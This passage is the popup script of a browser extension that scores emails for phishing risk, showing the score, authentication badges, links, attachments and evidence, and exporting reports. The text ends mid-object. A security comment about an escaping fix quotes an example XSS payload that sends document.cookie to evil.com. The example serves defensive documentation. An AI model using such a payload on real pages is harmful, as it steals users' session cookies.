const OUTCOME_COLORS = {
  SAFE_INBOX: "#1e7d4b",
  WARNING_BANNER: "#c9962c",
  QUARANTINE: "#c0392b"
};
const OUTCOME_LABELS = {
  SAFE_INBOX: "Low risk",
  WARNING_BANNER: "Inbox + Warning",
  QUARANTINE: "Quarantine"
};
const CATEGORY_LABELS = { sender: "Sender", content: "Content", ai: "AI language", links: "Links", attachments: "Attachments", platform: "Platform" };
const CATEGORY_ICONS = { sender: "🪪", content: "📝", ai: "🧠", links: "🔗", attachments: "📎", platform: "🏳️" };
const AEGIS_DASHBOARD_URL = "https://argus-theta-three.vercel.app/";

// BUG FIX (round-7, security): every place below that builds HTML via a
// template string and inserts it with .innerHTML now escapes user/attacker
// -controlled text first. This popup previously inserted the raw email
// subject, link anchor text, and sender address straight into innerHTML.
// All three are attacker-controlled — an email's Subject header or a
// link's visible text is read via .textContent (which decodes entities),
// stored as-is, and was later re-inserted as literal HTML. A subject like
// `Hi <img src=x onerror=fetch('https://evil.com/x?c='+document.cookie)>`
// would execute inside this popup's page — which has chrome.storage and
// chrome.tabs access — the moment the popup opened. escapeHtml() below
// neutralizes the five characters that matter for breaking out of text
// content in HTML.
function escapeHtml(str) {
  return String(str == null ? "" : str).replace(/[&<>"']/g, ch => (
    { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[ch]
  ));
}

const contentEl = document.getElementById("content");
const scanBtn = document.getElementById("scanBtn");
const consentPanel = document.getElementById("consentPanel");
const consentEmailEl = document.getElementById("consentEmail");
const historySection = document.getElementById("historySection");
const historyList = document.getElementById("historyList");
const autoScanCheckbox = document.getElementById("autoScanCheckbox");
const autoScanListCheckbox = document.getElementById("autoScanListCheckbox");
const zoneList = document.getElementById("zoneList");
const zoneEmpty = document.getElementById("zoneEmpty");
const dangerCountEl = document.getElementById("dangerCount");
const moderateCountEl = document.getElementById("moderateCount");
const trustedSenderList = document.getElementById("trustedSenderList");
const trustedSenderEmpty = document.getElementById("trustedSenderEmpty");
const trustedMessageList = document.getElementById("trustedMessageList");
const trustedMessageEmpty = document.getElementById("trustedMessageEmpty");
const privacyActivityList = document.getElementById("privacyActivityList");
const privacyActivityEmpty = document.getElementById("privacyActivityEmpty");
const clearPrivacyLogBtn = document.getElementById("clearPrivacyLogBtn");
const gmailOAuthStatusEl = document.getElementById("gmailOAuthStatus");
const gmailOAuthDot = document.getElementById("gmailOAuthDot");
const gmailOAuthMessage = document.getElementById("gmailOAuthMessage");
const connectGmailBtn = document.getElementById("connectGmailBtn");
const disconnectGmailBtn = document.getElementById("disconnectGmailBtn");
const outlookOAuthStatusEl = document.getElementById("outlookOAuthStatus");
const outlookOAuthDot = document.getElementById("outlookOAuthDot");
const outlookOAuthMessage = document.getElementById("outlookOAuthMessage");
const connectOutlookBtn = document.getElementById("connectOutlookBtn");
const disconnectOutlookBtn = document.getElementById("disconnectOutlookBtn");

let activeTabId = null;
let activeTabUrl = "";
let currentEmail = null;
let currentSubject = "";
let currentIdentity = null;
let currentSnapshot = null;
let currentZone = "danger";
let currentResult = null;
const ENGINE_VERSION = chrome.runtime.getManifest().version;

function sameMessageText(a, b) {
  return String(a || "").trim().toLowerCase() === String(b || "").trim().toLowerCase();
}

function diagnosticMatchesCurrentMessage(diagnostic) {
  return !!diagnostic && sameMessageText(diagnostic.email, currentEmail) &&
    sameMessageText(diagnostic.subject, currentSubject);
}

function requestManualScan(statusMessage = "Scanning…") {
  if (!activeTabId || !currentEmail) return Promise.resolve(false);
  renderEmpty(statusMessage);
  return new Promise(resolve => {
    chrome.tabs.sendMessage(
      activeTabId,
      { type: "MANUAL_SCAN", email: currentEmail, subject: currentSubject, messageIdentityKey: currentIdentity },
      async response => {
        const runtimeMessage = chrome.runtime.lastError?.message;
        if (runtimeMessage || !response?.ok) {
          renderScanFailure({
            email: currentEmail,
            subject: currentSubject,
            platform: "Gmail/Outlook Web",
            error: runtimeMessage || "The currently open message could not be matched for scanning.",
            version: ENGINE_VERSION,
            ts: Date.now()
          });
          resolve(false);
          return;
        }
        // Render the exact result returned by the forced scan. Outlook's
        // reading pane and storage notifications can race one another; using
        // the direct response prevents the popup from retaining the old score.
        if (response.result) {
          renderResult(response.result);
          await renderHistory(currentEmail);
          await renderZoneList();
        } else {
          await loadAndRenderCurrentEmail();
        }
        resolve(true);
      }
    );
  });
}

// ---------- Tab navigation ----------

document.querySelectorAll(".pd-tab").forEach(tabBtn => {
  tabBtn.addEventListener("click", () => {
    document.querySelectorAll(".pd-tab").forEach(b => b.classList.remove("pd-tab-active"));
    document.querySelectorAll(".pd-tab-panel").forEach(p => p.classList.remove("pd-tab-panel-active"));
    tabBtn.classList.add("pd-tab-active");
    document.getElementById(`tab-${tabBtn.dataset.tab}`).classList.add("pd-tab-panel-active");
    if (tabBtn.dataset.tab === "zones") renderZoneList();
    if (tabBtn.dataset.tab === "privacy") renderPrivacyActivity();
  });
});

document.querySelectorAll(".pd-zone-btn").forEach(btn => {
  btn.addEventListener("click", () => {
    document.querySelectorAll(".pd-zone-btn").forEach(b => b.classList.remove("pd-zone-btn-active"));
    btn.classList.add("pd-zone-btn-active");
    currentZone = btn.dataset.zone;
    renderZoneList();
  });
});

// ---------- Gauge (speedometer) ----------

function buildGaugeSVG(score) {
  const boundedScore = Math.max(0, Math.min(100, Number(score) || 0));
  const angle = 180 - (boundedScore / 100) * 180;
  const rad = (angle * Math.PI) / 180;
  const cx = 110, cy = 84, r = 70;
  const needleX = cx + r * Math.cos(rad);
  const needleY = cy - r * Math.sin(rad);

  return `
    <svg viewBox="0 0 220 112" role="img" aria-label="Trust score ${boundedScore} out of 100">
      <path d="M 28 82 Q 56 67 61 27" stroke="#c9362b" stroke-width="17" fill="none" stroke-linecap="round"/>
      <path d="M 72 25 Q 110 36 148 25" stroke="#d09a20" stroke-width="17" fill="none" stroke-linecap="round"/>
      <path d="M 159 27 Q 164 67 192 82" stroke="#1d8548" stroke-width="17" fill="none" stroke-linecap="round"/>
      <line x1="${cx}" y1="${cy}" x2="${needleX.toFixed(2)}" y2="${needleY.toFixed(2)}" stroke="#182a4e" stroke-width="4" stroke-linecap="round"/>
      <circle cx="${cx}" cy="${cy}" r="6" fill="#182a4e"/>
    </svg>
  `;
}

function openAegisDashboard() {
  chrome.tabs.create({ url: AEGIS_DASHBOARD_URL });
}

// ---------- Home tab rendering ----------

function renderSummaryRows(summary) {
  if (!summary) return "";
  return Object.entries(summary)
    .filter(([, items]) => items && items.length > 0)
    .map(([key, items]) => `
      <div class="pd-summary-row">
        <span class="pd-summary-label">${CATEGORY_ICONS[key] || ""} ${CATEGORY_LABELS[key] || key}</span>
        <ul class="pd-summary-items">${items.map(i => `<li>${escapeHtml(i.label)}${typeof i.delta === "number" ? ` <strong class="pd-score-delta">${i.delta > 0 ? "+" : ""}${i.delta}</strong>` : ""}</li>`).join("")}</ul>
      </div>
    `).join("");
}

function renderStats(stats) {
  if (!stats) return "";
  const ageText = typeof stats.senderDomainAgeDays === "number"
    ? stats.senderDomainAgeDays + " days"
    : "Unknown";
  const seenText = typeof stats.senderFirstSeenDays === "number"
    ? (stats.senderFirstSeenDays === 0 ? "First time seen by A.E.G.I.S." : `${stats.senderFirstSeenDays} day(s)`)
    : "Unknown";
  return `
    <div class="pd-summary-row">
      <span class="pd-summary-label">📊 Stats</span>
      <ul class="pd-summary-items">
        <li>Links scanned: ${stats.linksScanned} · unique risky links: ${stats.riskyLinks ?? stats.linksFlagged ?? 0} · risk signals: ${stats.linkRiskSignals ?? stats.linksFlagged ?? 0}</li>
        <li>Attachments scanned: ${stats.attachmentsScanned} · flagged: ${stats.attachmentsFlagged}</li>
        <li>Sender identity mismatches: ${stats.identityMismatchCount ?? 0}</li>
        <li>Unicode lookalike characters: ${stats.unicodeConfusableCount ?? 0}</li>
        <li>Sender domain age: ${ageText}</li>
        <li>Known to A.E.G.I.S. for: ${seenText}</li>
        <li>Risk phrases matched: ${stats.contentPhraseCount}</li>
        <li>Severity: ${stats.severity}</li>
      </ul>
    </div>
  `;
}

function displayAiBand(percent) {
  if (percent >= 95) return "very high";
  if (percent >= 75) return "high";
  if (percent >= 50) return "moderate";
  if (percent >= 25) return "low";
  return "minimal";
}

function renderAiSection(result) {
  const ai = result.aiClassification;
  if (!hasLanguageEstimate(ai)) return `
    <div class="pd-dashboard-section">
      <h2>🧠 AI language analysis</h2>
      <p>Language-risk percentage withheld for this scan.</p>
      <small>${escapeHtml(ai?.reason || "The local model input was unavailable. Deterministic checks still completed.")}</small>
    </div>`;
  const percent = typeof ai.probabilityPercent === "number" ? ai.probabilityPercent : Math.round((ai.probability || 0) * 1000) / 10;
  const terms = (ai.strongestPhishingTerms || []).slice(0, 5).map(item => escapeHtml(item.term)).join(" · ");
  return `
    <div class="pd-dashboard-section">
      <h2>🧠 AI language analysis</h2>
      <p><strong>${percent}% language-risk estimate</strong> · ${displayAiBand(percent)} band</p>
      ${terms ? `<p><strong>Words and phrases influencing this result:</strong><br>${terms}</p>` : "<p>No strong phishing-language feature was matched.</p>"}
      <small>Wording only · ${Number(ai.tokensAnalyzed) || 0} tokens · input ${escapeHtml(ai.inputFingerprint || "unavailable")}. The overall trust score is calculated separately.</small>
    </div>`;
}

function renderScoreCalculation(result) {
  const deductions = (result.breakdown || []).filter(item => typeof item.delta === "number" && item.delta < 0);
  const rows = deductions.map(item => `
    <li><span>${escapeHtml(item.label)}</span><strong>${item.delta}</strong></li>
  `).join("");
  return `
    <div class="pd-dashboard-section pd-calculation-section">
      <h2>🧮 How the score was calculated</h2>
      <ul class="pd-calculation-list">
        <li><span>Starting trust score</span><strong>100</strong></li>
        ${rows || '<li><span>No deductions applied</span><strong>0</strong></li>'}
        <li class="pd-calculation-total"><span>Final trust score</span><strong>${result.score}</strong></li>
      </ul>
      ${result.isKnownContact ? '<p class="muted small">Trusted sender reputation was accepted, while links, message content and attachments were still checked.</p>' : ''}
    </div>
  `;
}

// ---------- Authentication badges (SPF / DKIM / DMARC) ----------

const AUTH_BADGE_META = {
  pass: { cls: "pd-auth-pass", label: "Pass" },
  fail: { cls: "pd-auth-fail", label: "Not published" },
  none: { cls: "pd-auth-warn", label: "Monitor only" },
  quarantine: { cls: "pd-auth-pass", label: "Quarantine policy" },
  reject: { cls: "pd-auth-pass", label: "Reject policy" },
  published: { cls: "pd-auth-pass", label: "Published" },
  unknown: { cls: "pd-auth-unknown", label: "Unknown" },
  unavailable: { cls: "pd-auth-unknown", label: "Not available" }
};

const MESSAGE_AUTH_BADGE_META = {
  pass: { cls: "pd-auth-pass", label: "Pass" },
  fail: { cls: "pd-auth-fail", label: "Fail" },
  none: { cls: "pd-auth-warn", label: "None" },
  neutral: { cls: "pd-auth-warn", label: "Neutral" },
  temperror: { cls: "pd-auth-warn", label: "Temporary error" },
  policy: { cls: "pd-auth-warn", label: "Policy" },
  unknown: { cls: "pd-auth-unknown", label: "Unknown" },
  unavailable: { cls: "pd-auth-unknown", label: "Not available" }
};

function authBadge(name, status) {
  const meta = AUTH_BADGE_META[status] || AUTH_BADGE_META.unknown;
  return `<div class="pd-auth-chip ${meta.cls}"><span class="pd-auth-name">${name}</span><span class="pd-auth-status">${meta.label}</span></div>`;
}

function messageAuthBadge(name, status) {
  const meta = MESSAGE_AUTH_BADGE_META[status] || MESSAGE_AUTH_BADGE_META.unknown;
  return `<div class="pd-auth-chip ${meta.cls}"><span class="pd-auth-name">${name}</span><span class="pd-auth-status">${meta.label}</span></div>`;
}

function renderAuthSection(stats) {
  if (!stats) return "";
  return `
    <div class="pd-dashboard-section">
      <h2>🔐 Domain authentication posture</h2>
      <div class="pd-auth-row">
        ${authBadge("SPF", stats.spfStatus)}
        ${authBadge("DKIM", stats.dkimStatus)}
        ${authBadge("DMARC", stats.dmarcStatus)}
      </div>
      <p class="muted small pd-auth-note">“Published” means the sender domain advertises an SPF/DMARC policy. This is DNS posture, not proof that this particular email passed.</p>
    </div>
  `;
}

function renderMessageAuthSection(result) {
  const auth = result?.messageAuthentication;
  const stats = result?.stats || {};
  const provider = auth?.provider || stats.messageAuthProvider || "Mail provider";
  if (!auth) return "";
  if (!auth.available) {
    return `
      <div class="pd-dashboard-section pd-provider-auth-unavailable">
        <h2>🧾 ${escapeHtml(provider)} Verified Header Mode</h2>
        <p class="muted small pd-auth-note">Provider authentication results were unavailable for this scan. ${escapeHtml(auth.reason || `Reconnect ${provider} or open a fully loaded message and rescan.`)}</p>
      </div>
    `;
  }
  return `
    <div class="pd-dashboard-section pd-provider-auth">
      <h2>🧾 This message — ${escapeHtml(provider)} provider results</h2>
      <div class="pd-auth-row">
        ${messageAuthBadge("SPF", stats.messageSpfStatus)}
        ${messageAuthBadge("DKIM", stats.messageDkimStatus)}
        ${messageAuthBadge("DMARC", stats.messageDmarcStatus)}
      </div>
      <p class="muted small pd-auth-note">Reported by ${escapeHtml(stats.messageAuthSource || provider)} from selected metadata headers. A.E.G.I.S. stores only this result summary, not the original header or email body. This is provider verification, not independent DKIM cryptography.</p>
    </div>
  `;
}

// ---------- Attachment analysis ----------

function renderAttachmentsSection(result) {
  const atts = result.attachments;
  if (!atts || atts.length === 0) return "";
  return `
    <div class="pd-dashboard-section">
      <h2>📎 Attachments (${atts.length})</h2>
      <ul class="breakdown">
        ${atts.slice(0, 10).map(a => `<li>${escapeHtml(a.name || "")}</li>`).join("")}
      </ul>
    </div>
  `;
}

function renderActionAssurance(result) {
  const assurance = result?.actionAssurance;
  if (!assurance?.actions?.length) return "";
  const decisionMeta = {
    ALLOWED: { label: "Allowed", icon: "✓", cls: "pd-action-allowed" },
    VERIFY_FIRST: { label: "Verify first", icon: "!", cls: "pd-action-verify" },
    BLOCKED: { label: "Do not proceed", icon: "×", cls: "pd-action-blocked" },
    UNKNOWN: { label: "Unknown", icon: "?", cls: "pd-action-unknown" }
  };
  const rows = assurance.actions.map(action => {
    const meta = decisionMeta[action.decision] || decisionMeta.UNKNOWN;
    const missing = (action.requirements || []).filter(item => item.state !== "SATISFIED");
    return `<article class="pd-action-item ${meta.cls}">
      <div class="pd-action-title">
        <span class="pd-action-icon">${meta.icon}</span>
        <span><strong>${escapeHtml(action.label)}</strong><small>${escapeHtml(action.impact)} impact</small></span>
        <b>${meta.label}</b>
      </div>
      <p>${escapeHtml(action.reason)}</p>
      <div class="pd-action-coverage">Evidence coverage: ${Number(action.evidenceCoveragePercent) || 0}%</div>
      ${missing.length ? `<details ${action.decision === "ALLOWED" ? "" : "open"}><summary>Required evidence and safe next step</summary>
        <ul>${missing.map(item => `<li><strong>${escapeHtml(item.label)}:</strong> ${escapeHtml(item.detail)}</li>`).join("")}</ul>
        <ol>${(action.verificationSteps || []).map(step => `<li>${escapeHtml(step)}</li>`).join("")}</ol>
      </details>` : ""}
    </article>`;
  }).join("");
  return `<div class="pd-dashboard-section pd-action-assurance">
    <h2>🛡️ Proof-of-Action</h2>
    <p class="muted small">The email score describes risk. These decisions separately ask whether each requested action has enough evidence to proceed.</p>
    ${rows}
    <p class="pd-action-limitation">Authentication can support identity, but it cannot prove that a payment, login or data-sharing request was authorized.</p>
  </div>`;
}

function renderEvidenceChallenge(result) {
  const engine = result?.evidenceChallenge;
  if (!engine?.evidenceLedger?.length) return "";
  const statusMeta = {
    NO_CHALLENGE: { label: "No challenge", cls: "pd-challenge-clear" },
    CHALLENGE_REQUIRED: { label: "Verification required", cls: "pd-challenge-required" },
    DO_NOT_PROCEED: { label: "Do not proceed", cls: "pd-challenge-stop" }
  };
  const stateLabels = {
    OBSERVED: "Observed",
    PROVIDER_REPORTED: "Provider-reported",
    INFERRED: "Inferred",
    UNTRUSTED: "Untrusted",
    UNAVAILABLE: "Unavailable"
  };
  const meta = statusMeta[engine.overallStatus] || statusMeta.CHALLENGE_REQUIRED;
  const evidenceRows = engine.evidenceLedger.map(node => `
    <li class="pd-evidence-node pd-evidence-${String(node.state || "unavailable").toLowerCase().replace(/_/g, "-")}">
      <span><strong>${escapeHtml(node.label)}</strong><small>${escapeHtml(node.source)}</small></span>
      <b>${escapeHtml(stateLabels[node.state] || node.state)}</b>
      <p>${escapeHtml(node.detail)}</p>
    </li>`).join("");
  const challengeRows = (engine.challenges || []).map(challenge => `
    <article class="pd-challenge-item">
      <div><strong>${escapeHtml(challenge.actionLabel)}</strong><b>${escapeHtml(String(challenge.status || "").replace(/_/g, " "))}</b></div>
      <p>${escapeHtml(challenge.reason)}</p>
      ${(challenge.unresolvedEvidence || []).length ? `<details open><summary>${challenge.unresolvedEvidence.length} unresolved requirement(s)</summary><ul>${challenge.unresolvedEvidence.map(item => `<li><strong>${escapeHtml(item.label)}:</strong> ${escapeHtml(item.detail)}</li>`).join("")}</ul></details>` : ""}
      ${(challenge.safeVerificationSteps || []).length ? `<details open><summary>Independent verification checklist</summary><ol>${challenge.safeVerificationSteps.map(step => `<li>${escapeHtml(step)}</li>`).join("")}</ol></details>` : ""}
    </article>`).join("");
  const counts = engine.evidenceSummary?.stateCounts || {};
  return `<div class="pd-dashboard-section pd-evidence-challenge">
    <div class="pd-challenge-heading"><h2>⚖️ Evidence Challenge</h2><span class="${meta.cls}">${meta.label}</span></div>
    <p class="muted small">Phase 2 separates what was seen, what a provider reported, what was inferred and what remains unavailable. It does not alter the trust score.</p>
    <div class="pd-evidence-counts">
      <span>${Number(counts.OBSERVED) || 0} observed</span>
      <span>${Number(counts.PROVIDER_REPORTED) || 0} provider</span>
      <span>${Number(counts.INFERRED) || 0} inferred</span>
      <span>${Number(counts.UNAVAILABLE) || 0} unavailable</span>
    </div>
    <details class="pd-evidence-ledger" ${engine.overallStatus === "NO_CHALLENGE" ? "" : "open"}><summary>Evidence confidence ledger (${engine.evidenceLedger.length})</summary><ul>${evidenceRows}</ul></details>
    ${challengeRows ? `<div class="pd-challenge-list"><h3>Required challenges</h3>${challengeRows}</div>` : `<p class="pd-challenge-none">No additional challenge was generated for the detected read-only action.</p>`}
    <p class="pd-action-limitation">A completed checklist supports a safer decision; it does not prove human intent or authorization.</p>
  </div>`;
}

const GUARDIANS = {
  sentinel: {
    name: "Sentinel",
    role: "Identity & Domain",
    image: "assets/guardians/sentinel.png",
    icon: "◈",
    description: "Who is behind this email, and can I trust the identity?",
    sections: result => [renderAuthSection(result.stats || {}), renderMessageAuthSection(result)]
  },
  investigator: {
    name: "Investigator",
    role: "Evidence & Risk",
    image: "assets/guardians/investigator.png",
    icon: "⌕",
    description: "Let me show you what A.E.G.I.S. found.",
    sections: result => [renderEvidenceChallenge(result), `<div class="pd-dashboard-section pd-investigator-risk"><h2>Risk factor breakdown</h2><div class="pd-summary-rows">${renderSummaryRows(result.summary)}${renderStats(result.stats || {})}</div></div>`]
  },
  analyst: {
    name: "Analyst",
    role: "AI & Score",
    image: "assets/guardians/analyst.png",
    icon: "⌘",
    description: "Here is how the evidence contributes to the assessment.",
    sections: result => [renderAiSection(result)]
  },
  pathfinder: {
    name: "Pathfinder",
    role: "Links & Actions",
    image: "assets/guardians/pathfinder.png",
    icon: "↗",
    description: "Let’s see where this link actually leads and what you can safely do.",
    sections: result => [renderLinksSection(result), renderActionAssurance(result), renderAttachmentsSection(result)]
  }
};

function renderLinksSection(result) {
  if (!result.links?.length) {
    return `<div class="pd-dashboard-section pd-links-section"><h2>Link reputation & destination check</h2><p class="muted small">No visible links were found in this message.</p></div>`;
  }
  return `<div class="pd-dashboard-section pd-links-section">
    <h2>Link reputation &amp; destination check (${result.links.length})</h2>
    <ul class="breakdown">
      ${result.links.slice(0, 8).map(l => {
        let host = l.href || l;
        try { host = new URL(l.href || l).hostname; } catch (e) {}
        const textPart = l.text ? ` — anchor text: "${escapeHtml(l.text.slice(0, 30))}"` : "";
        return `<li><span class="pd-link-host">${escapeHtml(host)}</span>${textPart}</li>`;
      }).join("")}
    </ul>
  </div>`;
}

function renderGuardianCard(key, guardian, result) {
  const statuses = {
    sentinel: result.senderAddressUnavailable ? "Partial identity" : "Identity checked",
    investigator: result.evidenceChallenge?.overallStatus === "DO_NOT_PROCEED" ? "Verification required" : "Evidence ready",
    analyst: hasLanguageEstimate(result.aiClassification) ? "Analysis ready" : "Local model unavailable",
    pathfinder: result.links?.length ? `${result.links.length} link${result.links.length === 1 ? "" : "s"} checked` : "No links found"
  };
  return `<button class="pd-guardian-card pd-guardian-${key}" type="button" data-guardian="${key}" aria-expanded="false">
    <div class="pd-guardian-art-wrap">
      <img class="pd-guardian-art" src="${guardian.image}" alt="" aria-hidden="true" />
      <span class="pd-guardian-sigil" aria-hidden="true">${guardian.icon}</span>
    </div>
    <div class="pd-guardian-copy">
      <strong>${guardian.name}</strong>
      <span>${guardian.role}</span>
      <small>${statuses[key]}</small>
    </div>
    <span class="pd-guardian-chevron" aria-hidden="true">›</span>
  </button>`;
}

function bindGuardianInteractions(result) {
  const cards = [...document.querySelectorAll(".pd-guardian-card")];
  const detail = document.getElementById("guardianDetail");
  const grid = document.getElementById("guardianGrid");
  const close = document.getElementById("guardianDetailClose");
  if (!cards.length || !detail || !grid) return;

  const openGuardian = key => {
    const guardian = GUARDIANS[key];
    if (!guardian) return;
    cards.forEach(card => {
      const active = card.dataset.guardian === key;
      card.classList.toggle("pd-guardian-selected", active);
      card.setAttribute("aria-expanded", active ? "true" : "false");
    });
    grid.classList.add("pd-guardian-grid-dimmed");
    detail.classList.remove("pd-hidden");
    detail.classList.add("pd-guardian-detail-open");
    detail.innerHTML = `
      <div class="pd-guardian-detail-head">
        <div class="pd-guardian-detail-portrait"><img src="${guardian.image}" alt="${guardian.name}" /></div>
        <div class="pd-guardian-detail-title"><span class="pd-guardian-detail-sigil">${guardian.icon}</span><div><strong>${guardian.name}</strong><span>${guardian.role}</span></div></div>
        <button id="guardianDetailClose" class="pd-guardian-close" type="button" aria-label="Close ${guardian.name} details">×</button>
      </div>
      <p class="pd-guardian-detail-intro">${guardian.description}</p>
      <div class="pd-guardian-detail-body">${guardian.sections(result).filter(Boolean).join("")}</div>
    `;
    detail.querySelector("#guardianDetailClose")?.addEventListener("click", closeGuardian);
    detail.scrollIntoView({ behavior: "smooth", block: "nearest" });
  };

  const closeGuardian = () => {
    detail.classList.remove("pd-guardian-detail-open");
    detail.classList.add("pd-hidden");
    grid.classList.remove("pd-guardian-grid-dimmed");
    cards.forEach(card => {
      card.classList.remove("pd-guardian-selected");
      card.setAttribute("aria-expanded", "false");
    });
  };

  cards.forEach(card => card.addEventListener("click", () => openGuardian(card.dataset.guardian)));
  close?.addEventListener("click", closeGuardian);
}

function renderResult(result) {
  currentResult = result;
  const incompleteLowRisk = result.scanCoverage?.retryDomainChecks && result.outcome === "SAFE_INBOX";
  const color = incompleteLowRisk ? OUTCOME_COLORS.WARNING_BANNER : OUTCOME_COLORS[result.outcome] || "#8a93a3";
  const label = incompleteLowRisk ? "Checks incomplete" : OUTCOME_LABELS[result.outcome] || result.outcome;
  const v = result.verdict || {};
  const coverage = result.scanCoverage || {
    mode: "partial", completed: [], unavailable: ["Coverage details"], skipped: []
  };
  const gaps = [
    coverage.unavailable.length && "Unavailable checks include " + coverage.unavailable.join(", ") + ".",
    coverage.skipped?.length && "Skipped checks include " + coverage.skipped.join(", ") + "."
  ].filter(Boolean);
  const coverageLabel = coverage.mode === "partial" ? "Partial scan" : coverage.mode === "trusted" ? "Trusted-sender scan" : coverage.mode === "trusted-message" ? "Trusted-message scan" : coverage.mode === "verified" ? "Verified Outlook scan" : "Full scan";
  const statusMessage = coverage.retryDomainChecks
    ? (v.message || "") + " Domain checks are incomplete. Rescan when connected."
    : result.senderAddressUnavailable
    ? "Some identity evidence is unavailable in this view."
    : (v.message || "A.E.G.I.S. completed the available checks.");

  contentEl.innerHTML = `
    <div class="pd-home-shell">
      <div class="pd-email-context">
        <span class="pd-email-label">CURRENT EMAIL</span>
        <strong>${escapeHtml(result.senderLabel || result.email)}</strong>
      </div>
      ${result.senderAddressUnavailable ? '<p class="pd-partial-scan-note">Partial scan: Outlook hid the sender address in this view, so some identity and domain checks are unavailable.</p>' : ''}

      <div class="pd-gauge-wrap pd-home-gauge">
        ${buildGaugeSVG(result.score)}
        <div class="pd-gauge-score" style="color:${color}">${result.score}<span>/100</span></div>
        <div class="pd-gauge-label" style="color:${color}">${label}</div>
        <div class="pd-home-verdict" style="border-color:${color}">
          <span class="pd-verdict-icon">${v.icon || ""}</span>
          <div><strong>${escapeHtml(v.title || label)}</strong><span>${escapeHtml(statusMessage)}</span></div>
        </div>
        <div class="pd-scan-coverage"><span>${coverageLabel}</span><span>${coverage.completed.length} checks completed${coverage.unavailable.length ? ` · ${coverage.unavailable.length} unavailable` : ""}</span></div>
        ${gaps.length ? '<details><summary>Check details</summary><small>' + escapeHtml(gaps.join(" ")) + '</small></details>' : ""}
      </div>

      <div class="pd-guardian-intro"><strong>Explore the evidence</strong><span>Choose an area when you want more detail.</span></div>
      <div id="guardianGrid" class="pd-guardian-grid">
        ${Object.entries(GUARDIANS).map(([key, guardian]) => renderGuardianCard(key, guardian, result)).join("")}
      </div>
      <div id="guardianDetail" class="pd-guardian-detail pd-hidden" aria-live="polite"></div>

      <details class="pd-score-method">
        <summary><span>How was the score calculated?</span><span aria-hidden="true">+</span></summary>
        <div class="pd-score-method-body">${renderScoreCalculation(result)}</div>
      </details>

      <div class="pd-result-actions pd-home-actions">
        ${(result.isKnownContact || result.isTrustedMessage) ? `<button id="removeCurrentTrustBtn" class="pd-btn" type="button">${result.isTrustedMessage ? "Remove message trust" : "Remove trust"}</button>` : ''}
        <button id="exportPdfReportBtn" class="pd-btn pd-btn-primary" type="button">View / Export Full Report</button>
        <button id="exportJsonReportBtn" class="pd-btn" type="button">Export JSON</button>
      </div>
    </div>
  `;

  document.getElementById("removeCurrentTrustBtn")?.addEventListener("click", () =>
    removeTrust(result.email, true, !!result.isTrustedMessage, result.messageTrustKey, result.scanCacheKeyEmail)
  );
  document.getElementById("exportPdfReportBtn")?.addEventListener("click", () => exportPdfScanReport(result));
  document.getElementById("exportJsonReportBtn")?.addEventListener("click", () => exportScanReport(result));
  bindGuardianInteractions(result);
  scanBtn.textContent = "Rescan this email";
}

async function removeTrust(email, rescanCurrent = false, isTrustedMessage = false, messageKey = null, scanCacheKeyEmail = "") {
  const latest = await chrome.storage.local.get(["contactWhitelist", "trustedMessageOverrides", "scanResultsByEmail"]);
  const updated = (latest.contactWhitelist || []).filter(itemEmail => itemEmail.toLowerCase() !== email.toLowerCase());
  const updatedMessages = (latest.trustedMessageOverrides || []).filter(key => key !== messageKey);
  const results = latest.scanResultsByEmail || {};
  delete results[email.toLowerCase()];
  if (scanCacheKeyEmail) delete results[String(scanCacheKeyEmail).toLowerCase()];
  await chrome.storage.local.set({ contactWhitelist: updated, trustedMessageOverrides: updatedMessages, scanResultsByEmail: results });
  await chrome.storage.local.remove("lastScan");
  await renderTrustedSenders();
  await renderTrustedMessages();
  const currentKey = currentEmail?.toLowerCase();
  if (rescanCurrent && activeTabId && (currentKey === email.toLowerCase() || currentKey === String(scanCacheKeyEmail).toLowerCase())) {
    await requestManualScan(isTrustedMessage ? "Message trust removed. Restoring Outlook partial-scan checks…" : "Trust removed. Rescanning with normal sender checks…");
  }
}

function buildScanReport(result) {
  const linkHosts = (result.links || []).map(link => {
    try { return new URL(link.href || link).hostname; } catch (e) { return "unparseable-link"; }
  });
  const actionAssurance = result.actionAssurance || null;
  const evidenceChallenge = result.evidenceChallenge || null;
  return {
    product: "A.E.G.I.S.",
    scanId: result.scanId || null,
    mailProvider: result.mailProvider || null,
    version: ENGINE_VERSION,
    exportedAt: new Date().toISOString(),
    reportId: `AEGIS-${Date.now()}-${Math.random().toString(16).slice(2, 8).toUpperCase()}`,
    sender: result.senderAddressUnavailable ? result.senderLabel : result.email,
    senderDisplayName: result.senderDisplayName || null,
    visibleReplyTo: result.replyToEmail || null,
    outlookIdentity: result.providerSenderEmail || result.providerFromEmail ? {
      providerSender: result.providerSenderEmail ? {
        email: result.providerSenderEmail,
        name: result.providerSenderDisplayName || null,
        meaning: "Mailbox reported by Microsoft Graph as sender; not human attribution."
      } : null,
      fromMailbox: result.providerFromEmail ? {
        email: result.providerFromEmail,
        name: result.providerFromDisplayName || null,
        meaning: "Author/from identity represented to the recipient."
      } : null,
      toRecipients: (result.providerToRecipients || []).slice(0, 20),
      ccRecipients: (result.providerCcRecipients || []).slice(0, 20),
      replyToRecipients: (result.providerReplyToRecipients || []).slice(0, 20)
    } : null,
    senderIdentityEvidence: result.senderIdentity || null,
    unicodeEvidence: result.unicodeEvidence || null,
    subject: result.subject || currentSubject,
    coverage: result.scanCoverage || { mode: "partial", completed: [], unavailable: ["Coverage details"], skipped: [] },
    scanDurationMs: result.scanDurationMs ?? null,
    score: result.score,
    outcome: result.outcome,
    verdict: result.verdict,
    deductions: (result.breakdown || []).filter(item => typeof item.delta === "number" && item.delta < 0),
    statistics: result.stats,
    aiClassification: result.aiClassification || null,
    aiInputDiagnostics: result.aiClassification ? {
      providerIndependentModel: true,
      inputVersion: result.aiClassification.inputVersion || null,
      inputFingerprint: result.aiClassification.inputFingerprint || null,
      inputCharacters: result.aiClassification.inputCharacters ?? null,
      tokensAnalyzed: result.aiClassification.tokensAnalyzed ?? null,
      extraction: result.extractionDiagnostics || null,
      comparabilityRule: "Two provider scans are directly comparable only when their AI input fingerprints match."
    } : null,
    assistantBoundary: {
      overridesDeterministicResults: false,
      statement: "Athena explains approved scan evidence and never changes the deterministic trust score, verdict or action decision."
    },
    evidencePassport: {
      schema: "aegis.evidence-passport",
      schemaVersion: "1.0",
      classification: "security-investigation-support",
      facts: {
        score: result.score,
        outcome: result.outcome,
        coverage: result.scanCoverage || null,
        providerAuthentication: result.messageAuthentication || null
      },
      inferences: {
        actionAssurance,
        evidenceChallenge,
